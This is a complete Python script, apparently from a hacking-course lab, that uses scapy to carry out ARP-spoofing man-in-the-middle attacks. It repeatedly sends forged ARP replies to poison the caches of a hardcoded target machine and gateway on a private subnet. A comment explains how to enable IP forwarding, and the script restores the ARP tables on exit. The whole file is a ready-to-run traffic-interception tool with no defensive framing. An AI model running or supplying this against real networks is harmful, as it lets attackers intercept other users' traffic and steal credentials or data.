#!/usr/bin/env python3

import scapy.all as scapy
import time

# echo 1 > /proc/sys/net/ipv4/ip_forward

def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    arp_broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = arp_broadcast/arp_request
    answered_list = scapy.srp(arp_request_broadcast, timeout=1, verbose=False)[0]
    
    return answered_list[0][1].hwsrc

def spoof(target_ip, spoof_ip):
    target_mac = get_mac(target_ip)

    packet = scapy.Ether(dst=target_mac) / scapy.ARP(
        op=2,
        pdst=target_ip,
        hwdst=target_mac,
        psrc=spoof_ip
    )

    scapy.sendp(packet, verbose=False)

def restore(destination_ip, source_ip):
    destination_mac = get_mac(destination_ip)
    source_mac = get_mac(source_ip)

    packet = scapy.Ether(dst=destination_mac) / scapy.ARP(
        op=2,
        pdst=destination_ip,
        hwdst=destination_mac,
        psrc=source_ip,
        hwsrc=source_mac
    )

    scapy.sendp(packet, count=4, verbose=False)
    


target_ip = "192.168.44.144"
gateway_ip = "192.168.44.2"
try:
    sent_packets_count = 0
    while True:
        spoof(target_ip, gateway_ip)
        spoof(gateway_ip, target_ip)
        sent_packets_count += 2
        print(f"\r[+] Packets sent: {sent_packets_count}", end="", flush=True)       
        time.sleep(2)
except KeyboardInterrupt:
    print("\n[+] Detected CTRL+C ... Restting ARP tables... Please wait.\n")
    restore(target_ip, gateway_ip)
    restore(gateway_ip, target_ip)         